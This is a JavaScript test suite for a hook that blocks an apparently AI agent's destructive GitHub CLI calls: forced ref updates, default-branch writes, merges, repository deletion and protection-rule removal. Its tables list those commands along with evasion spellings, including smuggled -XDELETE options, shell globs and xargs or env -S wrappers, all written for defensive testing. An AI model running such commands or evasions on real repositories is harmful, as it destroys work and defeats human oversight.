/**
 * #2663: the gh calls that write the refs or the repository of GitHub, or merge, through the API (`gh api`) or
 * `gh repo sync --force` are refused by the hook (toolDecision) with the table of src/gh-api-write.mjs, the module the
 * exec-time shim imports too. No real GitHub API is called: the hook reads the command text only.
 *
 * Before this change (main at 2e93ba5fd), toolDecision gave null for every row marked 新しく止まる below; the rows
 * marked 今も止まる were refused already (the merge evidence of an enqueue, an unreadable graphql query).
 */
import {test} from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import {spawnSync} from 'node:child_process';
import {toolDecision} from '../src/edit-context.mjs';
import {writeCalls,ghWriteDecision} from '../src/merge-guard.mjs';
import {valueText} from '../src/literal-vars.mjs';
import {ghWriteShape,WRITE_ROWS,WRITE_KINDS} from '../src/gh-api-write.mjs';
import {shimShape,shimVerdict} from '../src/exec-shim.mjs';
import {writeEvidence} from '../src/merge-evidence.mjs';
import {kindsOf} from '../src/write-guidance.mjs';
import {tempDir} from './helpers/temp-dir.mjs';

const H='0123456789abcdef0123456789abcdef01234567',ID='PR_kwDOtest7';
const T0=Date.parse('2026-12-15T00:00:00Z');
const iso=ms=>new Date(ms).toISOString();
const passed=()=>{
 const r={schema:'asc-merge-check/v1',mode:'before-merge',repo:'o/r',pr:12,head:H,base:'main',baseSha:'c'.repeat(40),passed:true};
 return {...r,read:{startedAt:iso(T0-2000),finishedAt:iso(T0-1000),content:{repo:r.repo,pr:r.pr,head:r.head,base:r.base,baseSha:r.baseSha,checks:[{context:'linux',state:'pass'}],prNodeId:ID}}};
};
function repo(t){
 const root=tempDir('asc-gh-api-write-');t.after(()=>fs.rmSync(root,{recursive:true,force:true}));
 const git=(...args)=>{const p=spawnSync('git',args,{cwd:root,encoding:'utf8'});assert.equal(p.status,0,p.stderr);};
 git('init','-q','--template=');git('-c','user.name=t','-c','user.email=t@e','commit','-q','--allow-empty','-m','init');
 return root;
}
const decide=(cwd,command,{env={}}={})=>toolDecision({session_id:'s',cwd,tool_name:'Bash',tool_input:{command}},{env,now:T0+1000});
const q=s=>`'${s}'`;
const gql=doc=>`gh api graphql -f query=${q(doc)}`;
// The form ASC's merge procedure writes (merge-check's mergeQueue next).
const ENQUEUE=`gh api graphql -f query='mutation($id:ID!,$h:GitObjectID!){enqueuePullRequest(input:{pullRequestId:$id,expectedHeadOid:$h}){mergeQueueEntry{state position enqueuedAt}}}' -f id=${ID} -f h=${H}`;

// Completion criterion 1: [command, the kind of the deny, 今も止まる|新しく止まる].
const STOPPED=[
 ['gh api -X PATCH repos/o/r/git/refs/heads/main -F sha=abc -F force=true','ghapi.force','新しく止まる'],
 ['gh api -X DELETE repos/o/r/git/refs/heads/main','ghapi.default','新しく止まる'],
 ['gh api -X POST repos/o/r/git/refs -f ref=refs/heads/main -f sha=abc','ghapi.default','新しく止まる'],
 ['gh api -X PUT repos/o/r/pulls/1/merge','ghapi.merge','新しく止まる'],
 ['gh api -X POST repos/o/r/merges -f base=main -f head=x','ghapi.default','新しく止まる'],
 ['gh api -X DELETE repos/o/r','ghapi.repo','新しく止まる'],
 ['gh repo sync --force','ghapi.force','新しく止まる'],
 [gql('mutation{mergePullRequest(input:{pullRequestId:"PR_1"}){clientMutationId}}'),'ghapi.merge','新しく止まる'],
 // Without the evidence of a passed merge-check: refused by the merge guard as before (merge-evidence).
 [ENQUEUE,'merge.evidence','今も止まる'],
 [gql('mutation{updateRef(input:{refId:"R_1",oid:"abc",force:true}){clientMutationId}}'),'ghapi.force','新しく止まる'],
 // updateRef names its ref by an id: the default branch cannot be ruled out.
 [gql('mutation{updateRef(input:{refId:"R_1",oid:"abc"}){clientMutationId}}'),'ghapi.refs','新しく止まる'],
 [gql('mutation{deleteRef(input:{refId:"R_1"}){clientMutationId}}'),'ghapi.refs','新しく止まる'],
 [gql('mutation{updateRefs(input:{repositoryId:"R",refUpdates:[]}){clientMutationId}}'),'ghapi.refs','新しく止まる'],
 [gql('mutation{deleteRepository(input:{repositoryId:"R"}){clientMutationId}}'),'ghapi.repo','新しく止まる'],
];

test('criterion 1: the REST, sync and GraphQL forms of a merge, force, default-branch write and repository deletion are refused',t=>{
 const root=repo(t);
 for(const [command,kind] of STOPPED){
  const d=decide(root,command);
  assert.equal(d?.decision,'deny',command);
  assert.ok(kindsOf(d).includes(kind),`${command}: ${kindsOf(d)}`);
 }
 // The rows that are new give the table's reason with its way to write the call.
 const d=decide(root,'gh api -X DELETE repos/o/r');
 assert.match(d.reason,/`gh api -X DELETE repos\/o\/r`は止めた/);
 assert.ok(d.reason.includes(WRITE_ROWS.repoDelete));
});

test('criterion 1: other spellings of the same writes are refused too',t=>{
 const root=repo(t);
 for(const [command,kind] of [
  // gh sends POST when there is a body and no -X.
  ['gh api repos/o/r/git/refs -f ref=refs/heads/main -f sha=abc','ghapi.default'],
  ['gh api --method=DELETE /repos/o/r/git/refs/heads/master','ghapi.default'],
  ['gh api -XPATCH repos/o/r/git/refs/heads/feature-x -F force=true -F sha=abc','ghapi.force'],
  // A raw -f force=true is a string; it is read as a force on the safe side.
  ['gh api -X PATCH repos/o/r/git/refs/heads/feature-x -f force=true -f sha=abc','ghapi.force'],
  ['gh api -X DELETE https://api.github.com/repos/o/r','ghapi.repo'],
  ['gh api -X DELETE repos/o/r/git/refs/refs/heads/main','ghapi.default'],
  ['gh api -X DELETE repos/o/r/git/refs/heads%2Fmain','ghapi.default'],
  ['gh api -X POST repos/{owner}/{repo}/pulls/1/merge -f merge_method=merge','ghapi.merge'],
  // gh fills {branch} with the current branch, which may be the default one.
  ['gh api -X PATCH repos/{owner}/{repo}/git/refs/heads/{branch} -F sha=abc','ghapi.unread'],
  ['gh api -X DELETE "repos/$R"','ghapi.unread'],
  ['gh api -X PUT "repos/$R/pulls/$N/merge"','ghapi.merge'],
  ['gh repo sync o/fork --force --branch main','ghapi.force'],
  [gql('mutation{x: enablePullRequestAutoMerge(input:{pullRequestId:"PR_1"}){clientMutationId}}'),'ghapi.merge'],
  [gql('mutation{createRef(input:{repositoryId:"R",name:"refs/heads/main",oid:"abc"}){clientMutationId}}'),'ghapi.default'],
  [gql('mutation{mergeBranch(input:{repositoryId:"R",base:"main",head:"x"}){clientMutationId}}'),'ghapi.default'],
  [`gh api graphql -f query=${q('mutation($f:Boolean!){updateRef(input:{refId:"R_1",oid:"abc",force:$f}){clientMutationId}}')} -F f=true`,'ghapi.force'],
  [`gh api graphql -f query=${q('mutation($n:String!){createRef(input:{repositoryId:"R",name:$n,oid:"abc"}){clientMutationId}}')} -f n=refs/heads/master`,'ghapi.default'],
  // A key is read where the document shows it, not inside a string or a comment, and every place it is given counts.
  [gql('mutation{mergeBranch(input:{repositoryId:"R",commitMessage:"""base:"feature" """,base:"main",head:"x"}){clientMutationId}}'),'ghapi.default'],
  [gql('mutation{mergeBranch(input:{repositoryId:"R",commitMessage:"base:\\"x\\"",base:"main",head:"x"}){clientMutationId}}'),'ghapi.default'],
  [gql('mutation{createRef(input:{repositoryId:"R",#name:"refs/heads/x"\n name:"refs/heads/main",oid:"a"}){clientMutationId}}'),'ghapi.default'],
  // A variable without a field takes the default of its definition.
  [gql('mutation($n:String="refs/heads/main"){createRef(input:{repositoryId:"R",name:$n,oid:"a"}){clientMutationId}}'),'ghapi.default'],
  [gql('mutation($f:Boolean=true){updateRef(input:{refId:"R",oid:"a",force:$f}){clientMutationId}}'),'ghapi.force'],
  [gql('mutation($n:String=$m){createRef(input:{repositoryId:"R",name:$n,oid:"a"}){clientMutationId}}'),'ghapi.unread'],
  // Another operation's default for the same name does not hide the one that may apply.
  [gql('mutation A($n:String="refs/heads/main"){createRef(input:{repositoryId:"R",name:$n,oid:"a"}){clientMutationId}} mutation B($n:String="refs/heads/x"){createRef(input:{repositoryId:"R",name:$n,oid:"a"}){clientMutationId}}'),'ghapi.unread'],
  [gql('query Q($n:String="refs/heads/x"){viewer{login}} mutation A($n:String="refs/heads/main"){createRef(input:{repositoryId:"R",name:$n,oid:"a"}){clientMutationId}}'),'ghapi.unread'],
  // GitHub takes repositories/<id> for repos/<owner>/<repo>.
  ['gh api -X DELETE repositories/123','ghapi.repo'],
  ['gh api -X DELETE "repositories/$ID"','ghapi.unread'],
  ['gh api -X DELETE repositories/123/git/refs/heads/main','ghapi.default'],
  // -f sends the string "false": only the typed -F force=false is not a force.
  ['gh api -X PATCH repos/o/r/git/refs/heads/feature-x -f sha=abc -f force=false','ghapi.force'],
  // An alias keeps the field's name; another field after an operation named as a mutation is still read.
  [gql('mutation addComment{x: mergePullRequest(input:{pullRequestId:"P"}){clientMutationId}}'),'ghapi.merge'],
  // An encoded / is a separator (a server may decode it before routing); a . or .. segment is not read.
  ['gh api -X DELETE repos/o/r/git%2Frefs%2Fheads%2Fmain','ghapi.default'],
  ['gh api -X DELETE repos/o/r/git/refs/heads/x/../main','ghapi.unread'],
  ['gh api -X DELETE repos/o/r/./git/refs/heads/x','ghapi.unread'],
  // The value of an option of gh repo sync that may split into words (B='x --force').
  ['gh repo sync --branch $B','ghapi.unread'],
  // A word the shell may change may be repo or sync (S=repo, C=sync, C='sync --force').
  // #2640 (step 2, PR #2679 comment 8135628623): an unquoted $S may also be pr merge (S='pr merge'): the merge guard refuses
  // it first (without it, ghapi.unread: below)
  ['gh $S sync --force','merge.chosen'],
  ['gh "$S" sync --force','ghapi.unread'],
  ['gh repo "$C" --force','ghapi.unread'],
  ['gh repo $C','ghapi.unread'],
  // Wrappers and nested shells are read as for the merge guard.
  ['env GH_DEBUG= gh api -X DELETE repos/o/r','ghapi.repo'],
  [`sh -c "gh api -X DELETE repos/o/r/git/refs/heads/main"`,'ghapi.default'],
  ["echo x && gh -H 'X-A: b' api -X DELETE repos/o/r",'ghapi.repo'],
 ]){
  const d=decide(root,command);
  assert.equal(d?.decision,'deny',command);
  assert.ok(kindsOf(d).includes(kind),`${command}: ${kindsOf(d)}`);
 }
});

test('criterion 2: reads, GraphQL queries, a feature branch update without force and the evidenced enqueue pass',t=>{
 const root=repo(t);
 for(const command of [
  'gh api repos/o/r/pulls/1',
  gql('query{viewer{login}}'),
  gql('{repository(owner:"o",name:"r"){defaultBranchRef{name}}}'),
  'gh api -X PATCH repos/o/r/git/refs/heads/feature-x -F sha=abc',
  'gh api -X PATCH repos/o/r/git/refs/heads/feature-x -F sha=abc -F force=false',
  // Explicitly GET: a read of the default branch's ref.
  'gh api -X GET repos/o/r/git/refs/heads/main',
  'gh api repos/o/r/pulls/1/merge',
  // Out of scope (#2637: measured first): other writes and deletions, a mutation not in the table.
  'gh api repos/o/r/issues/1/comments -f body=hi',
  'gh api repos/o/r/issues/1/comments --input f.json',
  'gh api -X DELETE repos/o/r/issues/comments/1',
  'gh api "repos/$R/pulls/1/comments/$C/replies" -f body=x',
  'gh api -X PATCH repos/o/r -f description=x',
  gql('mutation{resolveReviewThread(input:{threadId:"T"}){thread{id}}}'),
  // A string or a comment that names a mutation is not one.
  gql('mutation{addComment(input:{subjectId:"I",body:"deleteRef and mergePullRequest"}){clientMutationId}}'),
  gql('mutation{mergeBranch(input:{repositoryId:"R",commitMessage:"base: main",base:"feature-x",head:"main"}){clientMutationId}}'),
  gql('mutation($n:String="refs/heads/feature-x"){createRef(input:{repositoryId:"R",name:$n,oid:"a"}){clientMutationId}}'),
  'gh api -X DELETE repositories/123/issues/comments/4',
  'gh repo sync',
  'gh repo sync o/fork --branch main',
  // A quoted value joined to its option keeps the option's name.
  'gh repo sync --branch="$BRANCH"',
  'gh "$S" view 12',
  'gh "$S" sync',
  // An operation name, an alias or an input key that is a name of the table names no field that runs.
  gql('mutation mergePullRequest{addComment(input:{subjectId:"I",body:"x"}){clientMutationId}}'),
  gql('mutation{deleteRef: addComment(input:{subjectId:"I",body:"x"}){clientMutationId}}'),
 ])assert.equal(decide(root,command),null,command);
 // The enqueue that ASC's merge procedure writes passes with the evidence of a passed merge-check.
 assert.equal(writeEvidence(passed(),{cwd:root,now:T0}).written,true);
 assert.equal(decide(root,ENQUEUE),null);
 assert.deepEqual(writeCalls(ENQUEUE),[]);
});

test('criterion 3: a method, body or query that the words do not show is refused where it may be one of the kinds',t=>{
 const root=repo(t);
 for(const [command,kind,today] of [
  ['gh api -X "$M" repos/o/r/git/refs/heads/x','ghapi.unread','新しく止まる'],
  ['gh api --input file.json repos/o/r/git/refs','ghapi.unread','新しく止まる'],
  // gh sends -f values as written (only -F reads @file); a query that is a file name is not read, on the safe side.
  ['gh api graphql -f query=@file','ghapi.unread','新しく止まる'],
  ['gh api graphql -F query=@file','merge.queue.unreadable','今も止まる'],
  ['gh api graphql --input q.json','merge.queue.unreadable','今も止まる'],
  ['gh api -X PATCH repos/o/r/git/refs/heads/feature-x --input body.json','ghapi.unread','新しく止まる'],
  ['gh api -X PATCH repos/o/r/git/refs/heads/feature-x -F sha=abc -F force=@f','ghapi.unread','新しく止まる'],
  ['gh api -X POST repos/o/r/merges -f "base=$B" -f head=x','ghapi.unread','新しく止まる'],
  ['gh api -X DELETE "repos/o/r/git/refs/heads/$B"','ghapi.unread','新しく止まる'],
  ['gh api -X PATCH "$URL" -f a=b','ghapi.unread','新しく止まる'],
  ['gh api {-XDELETE,repos/o/r}','ghapi.unread','新しく止まる'],
  ['gh api {repos/o/r/git/refs/heads/main,-XDELETE}','ghapi.unread','新しく止まる'],
  // Hole A is an allow-list: an endpoint whose first character may come from a glob, a tilde, zsh's = or an expansion
  // may be an option (a file -XDELETE, $'\x2d…'), so it is not read, also as a read.
  ['gh api [-]XDELETE repos/o/r','ghapi.unread','新しく止まる'],
  ['gh api ?XDELETE repos/o/r','ghapi.unread','新しく止まる'],
  ["gh api ''?XDELETE repos/o/r",'ghapi.unread','新しく止まる'],
  ['gh api *DELETE repos/o/r','ghapi.unread','新しく止まる'],
  ['gh api ~- repos/o/r','ghapi.unread','新しく止まる'],
  ['gh api =x repos/o/r','ghapi.unread','新しく止まる'],
  ["gh api $'\\x2dXDELETE' repos/o/r",'ghapi.unread','新しく止まる'],
  // Hole B: a quoted variable may hold a route (R='o/r/git/refs/heads/main', R='o/r#'). A DELETE, PATCH or PUT is not
  // read; a POST only with a ref, base or query key, or a body that cannot be read.
  ['gh api -X DELETE "repos/o/r/issues/comments/$CID"','ghapi.unread','新しく止まる'],
  ['gh api -X DELETE "repos/o/$R/issues/1"','ghapi.unread','新しく止まる'],
  ['gh api -X PATCH "repos/$R/issues/1" -f title=x','ghapi.unread','新しく止まる'],
  ['gh api "repos/$R/issues/1/comments" -f ref=refs/heads/main -f sha=a','ghapi.default','新しく止まる'],
  ['gh api "repos/$R/issues/1/comments" -f base=main -f head=y','ghapi.default','新しく止まる'],
  ['gh api "repos/$R/x" -f query=\'mutation{deleteRef(input:{refId:"R"}){clientMutationId}}\'','ghapi.refs','新しく止まる'],
  ['gh api "repos/$R/x" -f "ref=$REF" -f sha=a','ghapi.unread','新しく止まる'],
  ['gh api "repos/$R/issues/1/comments" -F body=@msg.md','ghapi.unread','新しく止まる'],
  // A subcommand the shell may change, with a method after it (gh "$S" -X DELETE …, S=api).
  ['gh "$S" -X DELETE repos/o/r','ghapi.unread','新しく止まる'],
  ['gh $S -X DELETE repos/o/r','merge.chosen','新しく止まる'],
  ['gh "$S" --method=PATCH repos/o/r/git/refs/heads/main','ghapi.unread','新しく止まる'],
  // A variable at the place of the resource under a repository may name any route (RESOURCE=git/refs/heads/main).
  ['gh api -X PATCH "repos/o/r/$RESOURCE" -F sha=abc','ghapi.unread','新しく止まる'],
  ['gh api -X DELETE "repos/$R/$RESOURCE"','ghapi.unread','新しく止まる'],
  ['gh api -X DELETE "$URL"','ghapi.unread','新しく止まる'],
  // An endpoint not read takes a POST as GraphQL, a ref's creation or a merge of branches: judged by the body.
  ['gh api "$URL" -f ref=refs/heads/main -f sha=abc','ghapi.default','新しく止まる'],
  [`gh api "$URL" -f query=${q('mutation{deleteRef(input:{refId:"R"}){clientMutationId}}')}`,'ghapi.refs','新しく止まる'],
  ['gh api "$URL" --input body.json','merge.queue.unreadable','今も止まる'],
  [gql('mutation($in:UpdateRefInput!){updateRef(input:$in){clientMutationId}}'),'ghapi.unread','新しく止まる'],
 ]){
  const d=decide(root,command);
  assert.equal(d?.decision,'deny',`${command} (${today})`);
  assert.ok(kindsOf(d).includes(kind),`${command}: ${kindsOf(d)}`);
 }
 // Hole A's allow-list reads a literal endpoint, and one whose glob comes after a literal first character (the files it
 // may name do not begin with -): a read passes.
 for(const command of ['gh api repos/o/r/issues?since=2026-01-01','gh api repos/o/r/issues/comments?per_page=100','gh api repos/{owner}/{repo}/issues','gh api repos/o/r/contents/a[0].md','gh api user'])
  assert.equal(decide(root,command),null,command);
 // Without -f, -F, --input and a method it is a GET: it passes, whatever the endpoint holds.
 for(const command of ['gh api "$URL"','gh api "repos/$R/git/refs/heads/main"','gh api "repos/o/r/pulls/$N"','gh api "repos/$R/pulls/1/comments"','gh api "repos/$R/pulls" -X GET -f state=open','gh api "repos/o/r/issues/$N/comments" -f body=hi','gh api "repos/o/r/issues/$N/comments" -f body="$MSG"','gh api "repos/$R/x" -f ref=refs/heads/feature-x -f sha=a','gh api -X "$M" repos/o/r/issues/1/comments','gh api "$URL" -f body=x',`gh api "$URL" -f query=${q('{viewer{login}}')}`])
  assert.equal(decide(root,command),null,command);
});

test('criterion 5: a feature branch is written as git push does: its force update stops, its creation and deletion pass',t=>{
 const root=repo(t);
 assert.ok(kindsOf(decide(root,'gh api -X PATCH repos/o/r/git/refs/heads/feature-x -F sha=abc -F force=true')).includes('ghapi.force'));
 for(const command of [
  'gh api -X DELETE repos/o/r/git/refs/heads/feature-x',
  'gh api -X POST repos/o/r/git/refs -f ref=refs/heads/feature-x -f sha=abc',
  'gh api -X POST repos/o/r/merges -f base=feature-x -f head=main',
  gql('mutation{createRef(input:{repositoryId:"R",name:"refs/heads/feature-x",oid:"abc"}){clientMutationId}}'),
  'gh api -X POST repos/o/r/git/refs -f ref=refs/tags/v1 -f sha=abc',
 ])assert.equal(decide(root,command),null,command);
 // The default branches the caller knows (the shim reads the remote's HEAD) are default ones too.
 assert.equal(ghWriteShape(['gh','api','-X','DELETE','repos/o/r/git/refs/heads/trunk']),null);
 assert.equal(ghWriteShape(['gh','api','-X','DELETE','repos/o/r/git/refs/heads/trunk'],{defaultBranches:['trunk']})?.row,'default');
});

test('criterion 4: the hook and the shim judge each gh call by ghWriteShape of src/gh-api-write.mjs, with the same result',t=>{
 const root=repo(t);
 const argvs=[
  ...STOPPED.filter(([,k])=>k.startsWith('ghapi.')).map(([c])=>c),
  'gh api repos/o/r/pulls/1','gh api -X PATCH repos/o/r/git/refs/heads/feature-x -F sha=abc','gh api -X DELETE repos/o/r/git/refs/heads/feature-x',
 ].map(c=>[...c.matchAll(/(?:[^\s']+|'[^']*')+/g)].map(m=>m[0].replace(/'/g,'')));
 for(const argv of argvs){
  const command=argv.map(w=>/^[\w@%+=:,./-]+$/.test(w)?w:`'${w}'`).join(' ');
  const shape=ghWriteShape(argv);
  // The hook's reading of the Bash text gives the same row as the module on the argv.
  assert.deepEqual(writeCalls(command).map(w=>w.row),shape?[shape.row]:[],command);
  assert.equal(ghWriteDecision({tool_name:'Bash',tool_input:{command}},{env:{}})?.decision??null,shape?'deny':null,command);
  const hook=decide(root,command);
  assert.equal(hook?.decision??null,shape?'deny':null,command);
  // The shim reads the argv by the same function: its row is the hook's kind (the merge row is row 1, which the shim
  // leaves to the hook's decision), and its verdict refuses where the hook denies.
  assert.equal(shimShape('gh',argv.slice(1)),shape&&shape.row!=='merge'?WRITE_KINDS[shape.row]:null,command);
  if(shape)assert.ok(kindsOf(hook).includes(WRITE_KINDS[shape.row]),command);
  assert.equal(shimVerdict({prog:'gh',args:argv.slice(1),decision:hook}).action,shape?'refuse':'pass',command);
 }
 // Both import the one function: neither holds a table of its own.
 for(const file of ['src/merge-guard.mjs','src/exec-shim.mjs'])
  assert.match(fs.readFileSync(new URL(`../${file}`,import.meta.url),'utf8'),/^import \{[^}]*\bghWriteShape\b[^}]*\} from '\.\/gh-api-write\.mjs';$/m,file);
 // A literal argv is read literally: a word holding $ is a name, not a variable (no shell between); a method gh does not
 // know is not read.
 assert.equal(ghWriteShape(['gh','api','-X','DELETE','repos/o/r/issues/comments/$1']),null);
 assert.equal(ghWriteShape(['gh','api','-X','$M','repos/o/r/git/refs/heads/x'])?.row,'unread');
});

test('inputs that are missing or malformed do not let a write through',()=>{
 const del=['gh','api','-X','DELETE','repos/o/r/git/refs/heads/main'];
 for(const opts of [undefined,null,'x',7,{},{shell:null},{shell:'x'},{defaultBranches:null},{defaultBranches:[undefined,null,'',' ',1]},{defaultBranches:'main'}])
  assert.equal(ghWriteShape(del,opts)?.row,'default',JSON.stringify(opts));
 // Case does not hide a default branch, a route or a method.
 for(const argv of [['gh','api','-X','delete','Repos/o/r/GIT/REFS/heads/Main'],['gh','api','-X','PATCH','repos/o/r/git/refs/heads/MASTER','-F','sha=a']])
  assert.equal(ghWriteShape(argv)?.row,'default',argv.join(' '));
 assert.equal(ghWriteShape(['gh','api','-X','put','repos/o/r/PULLS/1/Merge'])?.row,'merge');
 // Not a gh call, or no words: nothing to judge (the other guards still judge the command).
 for(const cw of [undefined,null,[],'gh api -X DELETE repos/o/r',['git','push'],[undefined]])assert.equal(ghWriteShape(cw),null,String(cw));
 // A word that is not a string is read as its text.
 assert.equal(ghWriteShape(['gh','api','-X','DELETE',{toString:()=>'repos/o/r'}])?.row,'repoDelete');
});

test('the merge kind follows ASC_MERGE_GUARD; the others have no switch',t=>{
 const root=repo(t);
 assert.equal(decide(root,'gh api -X PUT repos/o/r/pulls/1/merge',{env:{ASC_MERGE_GUARD:'0'}}),null);
 assert.equal(decide(root,'gh api -X DELETE repos/o/r',{env:{ASC_MERGE_GUARD:'0',ASC_EXTERNAL_CHANGE_ASK:'0'}})?.decision,'deny');
 // A document that also forces a ref keeps that row when the merge row is off.
 const both=decide(root,gql('mutation{mergePullRequest(input:{pullRequestId:"P"}){clientMutationId} updateRef(input:{refId:"R",oid:"a",force:true}){clientMutationId}}'),{env:{ASC_MERGE_GUARD:'0',ASC_EXTERNAL_CHANGE_ASK:'0'}});
 assert.ok(kindsOf(both).includes('ghapi.force'),JSON.stringify(both));
});

test('code below the depth read that may hold one of the calls is refused',t=>{
 const root=repo(t);
 const deep='sh -c "sh -c \\"sh -c \\\\\\"sh -c \'gh repo sync --force\'\\\\\\"\\""';
 assert.deepEqual(writeCalls(deep).map(w=>w.row),['unread']);
 assert.equal(decide(root,deep)?.decision,'deny');
});

test('the decision on PR #2666 (comment 8132463303): no for-loop exception; a second positional, a split option value and words from xargs, find or env -S are not read',t=>{
 const root=repo(t);
 const unread=command=>{
  const d=decide(root,command);
  assert.equal(d?.decision,'deny',command);
  assert.ok(kindsOf(d).includes('ghapi.unread'),`${command}: ${kindsOf(d)}`);
  return d;
 };
 // #2826: an unfixed loop variable with a write marker remains unread.
 for(const command of [
  // #2720 (#2681 item 8, which narrows this decision): a literal list is read value by value (src/literal-vars.mjs),
  // so only a loop that may change the value at run time stays unread
  `for r in 1 2; do printf -vr %s 'o/r -X DELETE'; gh api repos/$r -X DELETE; done`,
  'for r in $(cat names); do gh api repos/o/r/$r -X DELETE; done',
 ]){
  const d=unread(command);
  assert.match(d.reason,/止めた。[^]*ため。書込みのmethod・本文・`--input`が無い読取りで、引用していない変数がendpointだけにあれば、そのまま通る。/,command);
 }
 for(const command of ['for r in a b; do gh api repos/o/r/$r; done','for r in 101 102 103; do gh api repos/o/r/actions/runs/$r/jobs --jq .total_count; done',
  'for id in a1 b2; do gh api repos/o/r/issues/comments/${id}; done','for r in o/a o/b; do gh api $r/pulls; done'])
  assert.equal(decide(root,command),null,command);
 // each value is judged as written: -XDELETE before the repository is its deletion
 assert.ok(kindsOf(decide(root,'for r in -XDELETE x; do gh api $r repos/o/r; done')).includes('ghapi.repo'));
 for(const command of ['for r in a b; do gh api "repos/o/r/$r"; done','for id in 1 2; do gh api "repos/o/r/actions/runs/$id/jobs" --jq .total_count; done'])
  assert.equal(decide(root,command),null,command);
 // 3: gh api takes one endpoint. A second positional means an earlier word is an option to gh ("$R" with R='-XDELETE');
 // a single "$URL" passes, and "$@" and arrays stay not read.
 for(const command of ['gh api "$R" repos/o/r','gh api "$A" "$B"','gh api "$A" $B','gh api repos/o/r/issues extra','gh api "$@"','gh api "${A[@]}"','gh api repos/o/r -- x'])unread(command);
 for(const command of ['gh api "$URL"','gh api "$URL" --paginate --jq .[].id','gh api -- "$URL"'])assert.equal(decide(root,command),null,command);
 // 4: a value-taking option whose value is an unquoted expansion (or a brace, or a glob at its first character) may
 // split into more options: short and long, joined or not, before or after api.
 for(const command of [
  'gh api -H $H repos/o/r/issues','gh api --header $H repos/o/r/issues','gh api --header=$H repos/o/r/issues','gh api -H$H repos/o/r/issues',
  'gh api repos/o/r/issues -f body=$MSG','gh api repos/o/r/issues --jq $Q','gh api repos/o/r/issues -q $Q','gh api repos/o/r/issues -X $M',
  'gh api repos/o/r/issues --hostname $GH_HOST','gh api repos/o/r/issues --cache $T','gh api repos/o/r/issues -p $P','gh api repos/o/r/issues -t $T',
  'gh api repos/o/r/issues --input $F','gh --hostname $GH_HOST api repos/o/r/issues','gh api -H "$@" repos/o/r/issues',
  'gh api -H $H','gh api -H {x,-XDELETE} repos/o/r','gh api -H ?XDELETE repos/o/r','gh api -X DELETE -H repos/o/*','gh api repos/o/r -[X]DELETE',
 ])unread(command);
 // #2640 (step 2): an unquoted variable before gh's command may be pr merge too: the merge guard refuses it first; without
 // the merge guard this table refuses the same calls
 for(const command of ['gh -H $H api repos/o/r/issues','gh $S sync --force','gh $S -X DELETE repos/o/r']){
  assert.ok(kindsOf(decide(root,command)).includes('merge.chosen'),command);
  assert.ok(kindsOf(decide(root,command,{env:{ASC_MERGE_GUARD:'0'}})).includes('ghapi.unread'),command);
 }
 for(const command of [
  'gh api -H "$H" repos/o/r/issues','gh api --header="$H" repos/o/r/issues','gh api repos/o/r/issues --jq .[].title','gh api repos/o/r/issues -q .[0].name',
  'gh api repos/o/r/issues --jq=.[0].title','gh api "repos/o/r/issues/$N/comments" -f body="$MSG"','gh -R o/r api repos/o/r/issues','gh -H "$H" api repos/o/r/issues',
 ])assert.equal(decide(root,command),null,command);
 // 5: words that xargs, parallel, find -exec/-execdir/-ok/-okdir, fd -x/-X or env -S give the call come from outside the
 // text (its input, file names, a string the hook does not split): not read, also as a read. Other gh calls pass.
 for(const command of [
  'echo -XDELETE | xargs gh api repos/o/r','xargs gh api repos/o/r/issues','ls | xargs -I{} gh api repos/o/r/pulls/{}','xargs -n1 env gh api repos/o/r',
  `xargs sh -c 'gh api repos/o/r/issues/$0'`,'echo --force | xargs gh repo sync','find . -name x -exec gh api repos/o/r/{} \\;','find . -execdir gh api repos/o/r \\;',
  'fd x -x gh api repos/o/r/{}','parallel gh api repos/o/r/{} ::: 1 2',`env -S 'gh api -XDELETE' repos/o/r`,`env --split-string='gh api repos/o/r'`,`env -iS'gh api' repos/o/r`,
 ])unread(command);
 // The refusal's way covers both: quote the value, and write the words on gh api instead of having xargs add them.
 assert.match(unread('gh api -H $H repos/o/r/issues').reason,/ため。書込みのmethod・本文・`--input`が無い読取りで、引用していない変数がendpointだけにあれば、そのまま通る。[^]*`-H "\$H"`/);
 assert.match(unread('xargs gh api repos/o/r').reason,/`xargs … gh`は止めた。[^]*`xargs`・`find -exec`・`env -S`等に`gh api`の語を足させず/);
 for(const command of ['gh pr list --json number --jq .[].number | xargs -I{} gh pr view {}','xargs gh issue view','find . -name "*.md" -exec grep -l x {} \\;','env FOO=1 gh api repos/o/r/issues'])
  assert.equal(decide(root,command),null,command);
});

// #2822 (coordinator's decision on the Issue: 確かめる): a ruleset or a branch protection write is asked by the hook
// (external.ask), and the exec-time shim runs it with a log line, as it does every ask. Before this change (main at
// 29bbba5dd) every command of PROTECTION_WRITES passed both.
const PROTECTION_WRITES=['gh api -X PUT repos/o/r/rulesets/1 --input f','gh api -X DELETE repos/o/r/rulesets/1','gh api -X POST repos/o/r/rulesets --input f',
 'gh api repos/o/r/rulesets -f name=x','gh api --method PATCH orgs/acme/rulesets/3 --input f','gh api -X POST orgs/acme/rulesets --input f','gh api -X DELETE repositories/42/rulesets/1',
 'gh api -XPUT https://api.github.com/repos/o/r/rulesets/1 --input f','gh -R o/r api -X put repos/o/r/rulesets/1 --input f',
 'gh api -X PUT repos/o/r/branches/main/protection --input f','gh api -X DELETE repos/o/r/branches/main/protection','gh api -X DELETE repos/o/r/branches/main/protection/required_status_checks',
 'gh api -X POST repos/o/r/branches/feature/x/protection/enforce_admins','gh api -X PATCH repos/o/r/branches/main/protection/required_pull_request_reviews -F required_approving_review_count=0',
 gql('mutation{deleteBranchProtectionRule(input:{branchProtectionRuleId:"x"}){clientMutationId}}'),gql('mutation{createBranchProtectionRule(input:{repositoryId:"r",pattern:"main"}){clientMutationId}}'),
 gql('mutation{updateBranchProtectionRule(input:{branchProtectionRuleId:"x"}){clientMutationId}}'),`${gql('mutation($id:ID!){updateRepositoryRuleset(input:{repositoryRulesetId:$id}){ruleset{id}}}')} -f id=1`,
 gql('mutation{createRepositoryRuleset(input:{sourceId:"r",name:"n",target:BRANCH,enforcement:ACTIVE,rules:[]}){ruleset{id}}}'),gql('mutation{deleteRepositoryRuleset(input:{repositoryRulesetId:"x"}){clientMutationId}}'),
 'R=o/r; gh api -X PUT repos/$R/rulesets/1 --input f',
 // case and a percent-encoded letter do not hide the route
 'gh api -X PUT repos/o/r/RULESETS/1 --input f','gh api -X PUT repos/o/r/Branches/main/Protection --input f','gh api -X PUT repos/o/r/rule%73ets/1 --input f'];
// Reads, other writes and forms that are not read stay as on main (a read passes; a form not read keeps its decision).
